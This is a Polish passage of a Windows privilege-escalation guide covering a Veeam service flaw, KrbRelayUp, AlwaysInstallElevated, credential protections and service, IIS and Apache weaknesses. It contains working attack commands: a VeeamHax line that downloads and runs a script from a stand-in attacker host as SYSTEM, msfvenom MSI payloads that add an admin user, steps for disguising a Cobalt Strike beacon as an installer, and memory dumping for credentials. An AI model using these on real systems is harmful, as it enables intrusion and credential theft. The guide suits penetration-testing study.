Veeam B&R < `11.0.1.1261` udostępnia usługę na localhost, nasłuchującą na **TCP/9401**, która przetwarza komunikaty kontrolowane przez atakującego i umożliwia wykonywanie dowolnych poleceń jako **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Rozpoznanie**: potwierdź obecność usługi nasłuchującej i jej wersję, np. za pomocą `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication oraz Cloud Connect używają podstawowej usługi kopii zapasowych, która **domyślnie działa na TCP/9401**. [Komunikat Veeam](https://www.veeam.com/kb4424) opisuje możliwość ujawnienia bez uwierzytelnienia zaszyfrowanych poświadczeń do konfiguracyjnej bazy danych w obrębie sieci kopii zapasowych; oddzielny, publicznie dostępny PoC pokazuje ścieżkę wykonywania poleceń jako **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Usługa może nasłuchiwać nie tylko na localhost, dlatego sprawdź jej rzeczywisty adres i PID.

- **Rozpoznanie**: potwierdź, że TCP/9401 należy do `Veeam.Backup.Service.exe`, a następnie sprawdź zainstalowany produkt i metadane poprawek. `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` są wskazówkami, ale nie wystarczają do pełnego sprawdzenia stanu poprawek.
- **Najwcześniejsze wersje z poprawką**: Veeam wskazuje **11a build 11.0.1.1261 P20230227** oraz **12 build 12.0.0.1420 P20230223** jako pierwsze wydania z poprawką; wcześniejsze wydania są podatne. Sama czteroczłonowa wersja pliku nie pozwala odróżnić bazowego buildu bez poprawki od późniejszej poprawki dla tych samych numerów buildów. Zanim uznasz build graniczny za poprawiony, zweryfikuj identyfikator poprawki w [historii buildów producenta](https://www.veeam.com/kb2680).
- **Eksploatacja**: umieść PoC, taki jak `VeeamHax.exe`, wraz z wymaganymi bibliotekami DLL Veeam w tym samym katalogu, a następnie uruchom payload jako SYSTEM przez lokalne gniazdo:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Usługa wykonuje polecenie jako SYSTEM.

Przytoczony PoC demonstruje wykonanie polecenia jako SYSTEM, gdy spełnione są dodatkowe warunki wstępne; komunikat producenta opisuje problem ujawnienia danych uwierzytelniających.

## KrbRelayUp

Pierwotny opis środowiska z ustawieniami domyślnymi brzmiał:

Luka umożliwiająca **lokalne podniesienie uprawnień** występuje w środowiskach **domenowych** Windows w określonych warunkach. Obejmują one środowiska, w których **podpisywanie LDAP nie jest wymuszane,** użytkownicy mają uprawnienia do własnych obiektów pozwalające im skonfigurować **delegowanie ograniczone oparte na zasobach (RBCD),** a także mogą tworzyć konta komputerów w domenie. Należy pamiętać, że te **wymagania** są spełnione przy **ustawieniach domyślnych**.

Lokalny relay Kerberos może doprowadzić od logowania z niższymi uprawnieniami do zapisu w katalogu wymagającego wyższych uprawnień, gdy odpowiedni serwer COM przeprowadzi uwierzytelnienie, a tożsamość, której uwierzytelnienie przekazano, ma uprawnienia do obiektu docelowego. [Dokumentacja KrbRelay](https://github.com/cube0x0/KrbRelay) opisuje zarówno zapisy LDAP związane z RBCD, jak i `msDS-KeyCredentialLink` (shadow credential); KrbRelayUp automatyzuje niektóre z tych ścieżek. Łańcuch oparty na RBCD wymaga odpowiednich uprawnień do delegowania i obiektu docelowego, natomiast łańcuch oparty na shadow credential wymaga uprawnień do zapisu danych uwierzytelniających opartych na kluczach oraz KDC obsługującego uwierzytelnianie certyfikatem. Żadna z tych ścieżek nie wynika z samej przynależności do domeny.

Sprawdź zasady [podpisywania LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) i [powiązania kanału LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) obowiązujące na danym kontrolerze domeny, listę ACL obiektu dla tożsamości, której uwierzytelnienie jest przekazywane, oraz poziomy uwierzytelniania i personifikacji wybranej klasy COM. Znaczenie mają typ logowania i kontekst poświadczeń wywołującego: sesja WinRM może zachowywać się inaczej niż logowanie interaktywne lub logowanie z nowymi poświadczeniami. Na wynik mogą też wpływać reguły zapory, routing OXID i zainstalowane aktualizacje. Traktuj liberalne zasady lub pasującą listę ACL jako przesłankę do dalszej analizy; pasywne rozpoznanie nie powinno uruchamiać wymuszenia uwierzytelnienia przez COM, przekazywania uwierzytelnienia ani zapisów w katalogu. Shadow credential konta komputera może pozwolić uzyskać bilet tego komputera, a osobna ścieżka DCSync jest możliwa tylko wtedy, gdy konto ma wymagane uprawnienia do replikacji katalogu.

**Exploit znajdziesz w** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Więcej informacji o przebiegu ataku znajdziesz pod adresem [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Jeśli** te 2 wpisy rejestru są **włączone** (wartość wynosi **0x1**), użytkownicy niezależnie od poziomu uprawnień mogą **instalować** (wykonywać) pliki `*.msi` jako NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Payloady Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Jeśli masz sesję meterpreter, możesz zautomatyzować tę technikę za pomocą modułu **`exploit/windows/local/always_install_elevated`**

### PowerUP

Użyj polecenia `Write-UserAddMSI` z PowerUp, aby utworzyć w bieżącym katalogu plik MSI dla systemu Windows służący do eskalacji uprawnień. Ten skrypt zapisuje wstępnie skompilowany instalator MSI, który wyświetla monit o dodanie użytkownika do grupy (dlatego potrzebny będzie dostęp do GIU):

```
Write-UserAddMSI
```

Wystarczy uruchomić utworzony plik binarny, aby podnieść uprawnienia.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Opakowanie MSI

Przeczytaj ten samouczek, aby dowiedzieć się, jak utworzyć opakowanie MSI za pomocą tych narzędzi. Pamiętaj, że możesz opakować plik „**.bat**”, jeśli chcesz **tylko** **wykonywać** **polecenia wiersza poleceń**.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Tworzenie MSI za pomocą WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Tworzenie MSI za pomocą Visual Studio

- Za pomocą Cobalt Strike lub Metasploit **wygeneruj** **nowy payload TCP dla Windows w formacie EXE** w `C:\privesc\beacon.exe`
- Otwórz **Visual Studio**, wybierz **Utwórz nowy projekt** i wpisz „installer” w polu wyszukiwania. Wybierz projekt **Kreator instalacji** i kliknij **Dalej**.
- Nadaj projektowi nazwę, na przykład **AlwaysPrivesc**, użyj **`C:\privesc`** jako lokalizacji, wybierz **umieść rozwiązanie i projekt w tym samym katalogu** i kliknij **Utwórz**.
- Klikaj **Dalej**, aż dojdziesz do kroku 3 z 4 (wybór plików do uwzględnienia). Kliknij **Dodaj** i wybierz wygenerowany przed chwilą payload Beacon. Następnie kliknij **Zakończ**.
- Zaznacz projekt **AlwaysPrivesc** w **Eksploratorze rozwiązań** i we **Właściwościach** zmień **TargetPlatform** z **x86** na **x64**.
  - Możesz też zmienić inne właściwości, takie jak **Autor** i **Producent**, dzięki czemu zainstalowana aplikacja może wyglądać bardziej wiarygodnie.
- Kliknij projekt prawym przyciskiem myszy i wybierz **Widok > Akcje niestandardowe**.
- Kliknij prawym przyciskiem myszy **Instaluj** i wybierz **Dodaj akcję niestandardową**.
- Kliknij dwukrotnie **Folder aplikacji**, wybierz plik **beacon.exe** i kliknij **OK**. Dzięki temu payload Beacon zostanie wykonany zaraz po uruchomieniu instalatora.
- We **Właściwościach akcji niestandardowej** zmień **Run64Bit** na **True**.
- Na koniec **zbuduj projekt**.
  - Jeśli pojawi się ostrzeżenie `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, upewnij się, że platforma jest ustawiona na x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Instalacja MSI

Aby uruchomić **instalację** złośliwego pliku `.msi` **w tle:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Aby wykorzystać tę podatność, możesz użyć: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antywirus-i-detektory"></span><span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antywirus i narzędzia wykrywające

### <span class="translation-source-anchor" id="audit-settings"></span>Ustawienia audytu

Te ustawienia decydują o tym, co jest **rejestrowane**, dlatego należy zwrócić na nie uwagę.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Warto wiedzieć, dokąd przesyłane są dzienniki przez Windows Event Forwarding.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** służy do **zarządzania hasłami lokalnych administratorów** i zapewnia, że każde hasło na komputerach dołączonych do domeny jest **unikalne, losowo generowane i regularnie aktualizowane**. Hasła te są bezpiecznie przechowywane w Active Directory. Dostęp do nich mają wyłącznie użytkownicy, którym przyznano wystarczające uprawnienia za pomocą list ACL; jeśli są upoważnieni, mogą przeglądać hasła lokalnych administratorów.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Jeśli WDigest jest aktywny, **hasła w postaci zwykłego tekstu są przechowywane w LSASS** (Local Security Authority Subsystem Service).\
[**Więcej informacji o WDigest na tej stronie**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Ochrona LSA

Począwszy od **Windows 8.1**, Microsoft wprowadził ulepszoną ochronę Local Security Authority (LSA), aby **blokować** próby **odczytu jej pamięci** lub wstrzyknięcia kodu przez niezaufane procesy, co dodatkowo zwiększa bezpieczeństwo systemu.\
[**Więcej informacji o ochronie LSA tutaj**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credential-guard"></span>Credentials Guard

**Credential Guard** wprowadzono w **Windows 10**. Jego celem jest ochrona poświadczeń przechowywanych na urządzeniu przed zagrożeniami, takimi jak ataki pass-the-hash. [**Więcej informacji o Credential Guard znajdziesz tutaj.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="buforowane-poświadczenia"></span><span class="translation-source-anchor" id="cached-credentials"></span>Poświadczenia zapisane w pamięci podręcznej

**Poświadczenia domenowe** są uwierzytelniane przez **Urząd zabezpieczeń lokalnych** (LSA) i wykorzystywane przez składniki systemu operacyjnego. Gdy dane logowania użytkownika zostaną uwierzytelnione przez zarejestrowany pakiet zabezpieczeń, zazwyczaj ustanawiane są poświadczenia domenowe tego użytkownika.\
[**Więcej informacji o poświadczeniach zapisanych w pamięci podręcznej**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Użytkownicy i grupy

### <span class="translation-source-anchor" id="enumerowanie-użytkowników-i-grup"></span><span class="translation-source-anchor" id="enumerate-users--groups"></span>Wyliczanie użytkowników i grup

Sprawdź, czy którakolwiek z grup, do których należysz, ma interesujące uprawnienia.

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="grupy-uprzywilejowane"></span><span class="translation-source-anchor" id="privileged-groups"></span>Uprzywilejowane grupy

Jeśli **należysz do uprzywilejowanej grupy, możesz podnieść swoje uprawnienia**. Dowiedz się tutaj, czym są uprzywilejowane grupy i jak wykorzystać je do podniesienia uprawnień:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipulowanie tokenami

**Dowiedz się więcej** o tym, czym jest **token**, na tej stronie: [**Tokeny Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Sprawdź poniższą stronę, aby **dowiedzieć się więcej o interesujących tokenach** i sposobach ich wykorzystania:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Zalogowani użytkownicy / Sesje

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Foldery domowe

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Polityka haseł

```bash
net accounts
```

### <span class="translation-source-anchor" id="pobieranie-zawartości-schowka"></span><span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Pobierz zawartość schowka

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Uruchomione procesy

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Uprawnienia do plików i folderów

Przede wszystkim, podczas wyświetlania listy procesów **sprawdź, czy w wierszu poleceń procesu znajdują się hasła**.\
Sprawdź, czy możesz **nadpisać któryś z uruchomionych plików binarnych** lub czy masz uprawnienia do zapisu w folderze zawierającym plik binarny, aby wykorzystać możliwe [**ataki DLL Hijacking**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Zawsze sprawdzaj, czy [**debuggery electron/cef/chromium** są uruchomione; możesz je wykorzystać do podniesienia uprawnień](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Proces nasłuchujący debuggera może działać krótko, więc jego brak w pojedynczym pasywnym sprawdzeniu portów nie dowodzi, że nigdy nie był dostępny. Dla każdego wykrytego procesu nasłuchującego ustal jego PID, właściciela procesu oraz to, czy użytkownik o niższych uprawnieniach może się z nim połączyć; sama nazwa aplikacji lub flaga debugowania nie potwierdza możliwości wykonania kodu między kontami użytkowników. Podczas rutynowego rozpoznania poprzestań na pasywnych czynnościach, zamiast wysyłać polecenia do debuggera.

**Sprawdzanie uprawnień do plików wykonywalnych procesów**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Sprawdzanie uprawnień do folderów zawierających pliki wykonywalne procesów (**[**DLL Hijacking**](dll-hijacking/index.html)**)**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="katalogi-dynamicznych-preprocessorów-snort"></span><span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Katalogi dynamicznych preprocesorów Snorta

Snort 2 może ładować biblioteki współdzielone z katalogu `dynamicpreprocessor directory` zadeklarowanego w konfiguracji wybranej za pomocą `snort.exe -c <config>`. Jeśli zaplanowane zadanie lub usługa uruchamia Snorta na innym koncie, sprawdź dokładnie tę konfigurację oraz listę ACL zadeklarowanego katalogu modułów. Jeśli Twój token pozwala tworzyć tam pliki, tę ścieżkę należy sprawdzić pod kątem możliwości wykonania kodu przy następnym ładowaniu modułów przez zadanie lub usługę. Zweryfikuj efektywne uprawnienia konta, na którym działa proces, aktywną konfigurację, zgodność modułów oraz wszelkie ograniczenia wynikające z odmowy dostępu lub uprawnień do udziału; sam katalog z możliwością zapisu nie dowodzi możliwości eskalacji uprawnień. [Dokumentacja dynamicznych preprocesorów Snorta](https://www.snort.org/documents/dpx-readme) opisuje ładowanie modułów podczas działania programu.

### <span class="translation-source-anchor" id="uprzywilejowana-usługa-sieciowa-z-zapisywalnym-katalogiem-dokumentów"></span><span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Uprzywilejowana usługa WWW z katalogiem głównym dokumentów umożliwiającym zapis

W instalacji Apache na Windows porównaj ścieżkę do pliku wykonywalnego usługi i konto, na którym działa, z `DocumentRoot` w aktywnym pliku `httpd.conf`. W przypadku typowego układu katalogów XAMPP sprawdź `C:\xampp\apache\conf\httpd.conf` oraz listę ACL skonfigurowanego katalogu głównego dokumentów, którym często jest `C:\xampp\htdocs`. Jeśli użytkownik o niższych uprawnieniach może tworzyć pliki w tym katalogu, a Apache działa jako `LocalSystem`, wykonanie kodu po stronie serwera może przekroczyć granicę uprawnień na hoście. Potwierdź, że usługa działa, że udostępniana jest dokładnie ta ścieżka oraz że pliki danego typu są przetwarzane przez mechanizm obsługi po stronie serwera; sama możliwość zapisu w katalogu głównym dowodzi jedynie możliwości tworzenia plików. Sprawdź listy ACL bez zapisywania pliku testowego:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

W typowej instalacji WAMP usługa może wskazywać na plik wykonywalny w katalogu wersjonowanym `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (lub `C:\wamp\...` w układzie 32-bitowym), z konfiguracją obok niego w `conf\httpd.conf` i domyślnym katalogiem głównym `C:\wamp64\www` lub `C:\wamp\www`. Sprawdź razem dokładną ścieżkę do pliku wykonywalnego usługi, tożsamość, z którą jest uruchamiana, efektywną wartość `DocumentRoot` (w tym rozwinięcie `${INSTALL_DIR}` i nadpisania przez hosty wirtualne) oraz listę ACL katalogu głównego. Możliwość zapisu w katalogu WAMP nie dowodzi, że Apache działa jako `SYSTEM` ani że wykonuje przesłany plik. [Dokumentacja Apache opisuje, w jaki sposób usługa Windows wybiera konfigurację](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="zapisywalny-katalog-główny-iis-i-tożsamość-sieciowa-puli-aplikacji"></span><span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Katalog główny IIS z możliwością zapisu a tożsamość puli aplikacji w sieci

W przypadku IIS przyporządkuj katalog fizyczny z możliwością zapisu do **aktywnej witryny/aplikacji** w `applicationHost.config`, a następnie ustal jej skonfigurowaną pulę i handler po stronie serwera. Kod umieszczony w udostępnianym katalogu działa z tożsamością puli tylko wtedy, gdy IIS przetwarza pliki tego typu, a trasa jest osiągalna. Zanim uznasz katalog z możliwością zapisu za możliwość wykonania kodu, sprawdź efektywne uprawnienia bieżącego użytkownika do tworzenia plików, stan działania witryny, handler oraz nadpisania ustawień dla poszczególnych ścieżek.

Dynamiczna kompilacja ASP.NET wprowadza osobną ścieżkę wymagającą sprawdzenia: pliki generowane w katalogu kompilacji aplikacji. Domyślnie jest to katalog `Temporary ASP.NET Files` pod odpowiednią instalacją .NET Framework, ale ustawienie `<compilation tempDirectory>` aplikacji może go zmienić. [Dokumentacja Microsoft opisuje lokalizację i podkatalogi poszczególnych aplikacji](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) oraz [zaleca izolowanie katalogów kompilacji, gdy pule aplikacji nie ufają sobie nawzajem](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Jeśli token o niższych uprawnieniach może zmieniać wygenerowany kod źródłowy w pamięci podręcznej **konkretnej** aplikacji, ustal, czy aplikacja ponownie kompiluje go z bardziej uprzywilejowaną [tożsamością procesu roboczego](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Sama lista ACL pliku lub katalogu nie dowodzi możliwości wykonania kodu: powiąż pamięć podręczną z aktywną aplikacją, efektywnym tokenem i listą ACL, ustawieniami kompilacji, tożsamością procesu oraz momentem ewentualnej ponownej kompilacji. Przeglądaj metadane tylko do odczytu; podczas enumeracji nie wyzwalaj kompilacji ani nie zmieniaj plików pamięci podręcznej.

Pula IIS skonfigurowana jako `ApplicationPoolIdentity` lub `NetworkService` zwykle uwierzytelnia się wobec zasobów domeny jako **konto komputera hosta**, nawet jeśli jej lokalny token ma niskie uprawnienia. `LocalSystem` ma już wysokie uprawnienia lokalne i również korzysta z konta komputera w sieci; `LocalService` zwykle przedstawia w sieci anonimowe poświadczenia. Pula `SpecificUser` korzysta zamiast tego ze skonfigurowanego dla niej konta. [Dokumentacja Microsoft opisuje te typy tożsamości](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) oraz [tożsamość sieciową puli aplikacji](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Jeśli ustawienie tożsamości pominięto, pula może dziedziczyć wartości domyślne, które różnią się między generacjami IIS, dlatego ustal efektywną konfigurację, zamiast wnioskować z nazwy puli. Jeśli wykonanie kodu jest możliwe w puli korzystającej w sieci z tożsamości konta komputera, oceń uprawnienia **tego konkretnego komputera** w katalogu. [DCSync](../active-directory-methodology/dcsync.md) wymaga uprawnień do replikacji w kontekście nazewniczym domeny; sam bilet konta komputera lub rola hosta ich nie dowodzą. Podczas pasywnej enumeracji należy sprawdzać konfigurację i listy ACL bez przesyłania pliku, uwierzytelniania się w sieci ani żądania biletów.

W przypadku handlera ASP.NET, którego kod źródłowy można odczytać i który uruchamia proces pomocniczy, prześledź każdą wartość pochodzącą z żądania przez uwierzytelnianie, odszyfrowanie, walidację i tworzenie polecenia. Handler, który dołącza zdekodowany token do `ProcessStartInfo("cmd", "/c ...")`, może pozwolić znakom specjalnym powłoki zmienić polecenie; [dokumentacja Microsoft opisuje znaki specjalne `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Ustal, czy niezaufany użytkownik może rzeczywiście wpłynąć na zdekodowaną wartość i dotrzeć do handlera, a następnie ustal efektywną tożsamość puli aplikacji lub tożsamość uzyskaną przez impersonację oraz tożsamość procesu potomnego. Sam dostęp do odczytu wiersza kodu źródłowego, nasłuch na localhost lub słabość formatu tokena nie dowodzą możliwości wykonania poleceń z podwyższonymi uprawnieniami. Podczas pasywnej enumeracji przeglądaj kod źródłowy i konfigurację puli bez wysyłania sfałszowanych żądań ani uruchamiania procesu pomocniczego.

W przypadku usługi PHP w systemie Windows ścieżka kontrolowana przez żądanie i przekazana do [`include` lub `require`](https://www.php.net/manual/en/function.include.php) może spowodować wykonanie pliku PHP zapisywalnego przez użytkownika o niższych uprawnieniach z tożsamością procesu roboczego. Potwierdź, że żądanie może dotrzeć do tej instrukcji, wyznaczona ścieżka wskazuje plik, który użytkownik o niższych uprawnieniach może modyfikować, a proces roboczy może odczytać, obowiązujące ograniczenia ścieżek PHP dopuszczają dołączenie pliku oraz proces roboczy rzeczywiście działa z wyższymi uprawnieniami. Sam nasłuch na interfejsie loopback lub plik z możliwością zapisu nie potwierdzają całego tego łańcucha; podczas pasywnej enumeracji sprawdź kod źródłowy, tożsamość usługi i listy ACL plików bez wywoływania endpointu.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Pozyskiwanie haseł z pamięci

Możesz utworzyć zrzut pamięci działającego procesu za pomocą **procdump** z pakietu sysinternals. Usługi takie jak FTP przechowują **poświadczenia w pamięci w postaci jawnej**; spróbuj wykonać zrzut pamięci i odczytać poświadczenia.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="niezabezpieczone-aplikacje-gui"></span><span class="translation-source-anchor" id="insecure-gui-apps"></span>Niebezpieczne aplikacje GUI

**Aplikacje działające jako SYSTEM mogą pozwolić użytkownikowi uruchomić CMD lub przeglądać katalogi.**

Przykład: „Windows Help and Support” (Windows + F1), wyszukaj „command prompt”, kliknij „Click to open Command Prompt”.

### <span class="translation-source-anchor" id="import-plików-projektów-z-podwyższonymi-uprawnieniami"></span><span class="translation-source-anchor" id="privileged-project-file-import"></span>Import plików projektu z podwyższonymi uprawnieniami

Aplikacja, która automatycznie otwiera projekty z katalogu przyjmującego pliki, do którego może zapisywać użytkownik o niższych uprawnieniach, przekracza granicę zaufania do danych wejściowych w kontekście konta używanego do importu. Sprawdź **dokładną ścieżkę z prawem zapisu**, proces lub zadanie, które ją otwiera, jego faktyczną tożsamość oraz wersję parsera. [Historyczny problem z otwieraniem i przywracaniem projektów Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) pozwalał na użycie zewnętrznych encji XML w metadanych projektu; encja sieciowa w Windows mogła spowodować uwierzytelnienie z konta wykonującego import, jeśli [zasady dotyczące wychodzącego ruchu SMB i NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) na to pozwalały. Jest to przesłanka wskazująca na ujawnienie poświadczeń, a nie natychmiastowy dostęp administratora: uzyskane dane muszą nadawać się do wykorzystania przez odrębną, dozwoloną lub podatną ścieżkę, a aktualne wersje trzeba ocenić pod kątem ich rzeczywistego stanu aktualizacji. Nie otwieraj spreparowanego projektu podczas pasywnej enumeracji; sprawdź przebieg importu i listy ACL.

## <span class="translation-source-anchor" id="services"></span>Usługi

Uprawnienie [`SC_MANAGER_CREATE_SERVICE` do obiektu Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) jest odrębne od uprawnień do istniejącej usługi. Pomyślne żądanie [`OpenSCManager` dostępu tylko do odczytu](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) w odniesieniu do tego uprawnienia jest przesłanką do dalszej analizy, a nie dowodem na to, że nową usługę można uruchomić. [`CreateService` zwraca uchwyt](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) z uprawnieniami dostępu do usługi zażądanymi podczas jej tworzenia; późniejsze ponowne otwarcie usługi powoduje osobne sprawdzenie dostępu i może się nie powieść, nawet jeśli pierwotnego uchwytu można użyć. Osobno zweryfikuj faktyczny token lokalny lub zdalny, uprawnienia przyznane uchwytowi, konto usługi, zasady uruchamiania i ścieżkę do pliku wykonywalnego. Nie twórz ani nie uruchamiaj usługi podczas pasywnej enumeracji.

W przypadku zdalnej instalacji usługi zestaw te uprawnienia SCM z udziałem na komputerze docelowym, do którego może zapisywać **ta sama sesja logowania sieciowego**, jego bazową listą ACL NTFS oraz lokalną ścieżką do pliku wykonywalnego, który może uruchomić konto usługi. Konto bez uprawnień administratora może przekroczyć tę granicę, jeśli istnieją zarówno wyjątkowo szerokie uprawnienia SCM, jak i możliwość umieszczenia pliku w wymaganej lokalizacji; udział administracyjny nie jest niezbędnym warunkiem. Sam dostęp do zapisu w udziale albo sama możliwość utworzenia usługi w SCM nie dowodzi, że nowa usługa może uruchomić się z uprawnieniami wyższej tożsamości.

Istniejąca usługa może wywoływać pomocniczy plik wykonywalny podczas uruchamiania, zamykania lub innego zdarzenia w cyklu życia, nawet jeśli nie ma go w jej `ImagePath`. Jeśli nazwa pliku pomocniczego jest rozwiązywana do katalogu, do którego może zapisywać użytkownik o niższych uprawnieniach, a usługa działa z uprawnieniami wyższej tożsamości, brakujący plik pomocniczy jest potencjalnym kandydatem do podmiany pod określonymi warunkami. Potwierdź **rzeczywisty kod usługi lub udokumentowane wywołanie pliku pomocniczego**, ustaloną ścieżkę do pliku wykonywalnego i kolejność wyszukiwania, uprawnienia do tworzenia plików w katalogu, tożsamość usługi oraz dostępny wyzwalacz zdarzenia w cyklu życia. Sam katalog usługi z prawem zapisu lub brakujący plik nie dowodzi, że usługa ładuje ten plik; podczas pasywnej analizy nie należy uruchamiać ani zatrzymywać usługi.

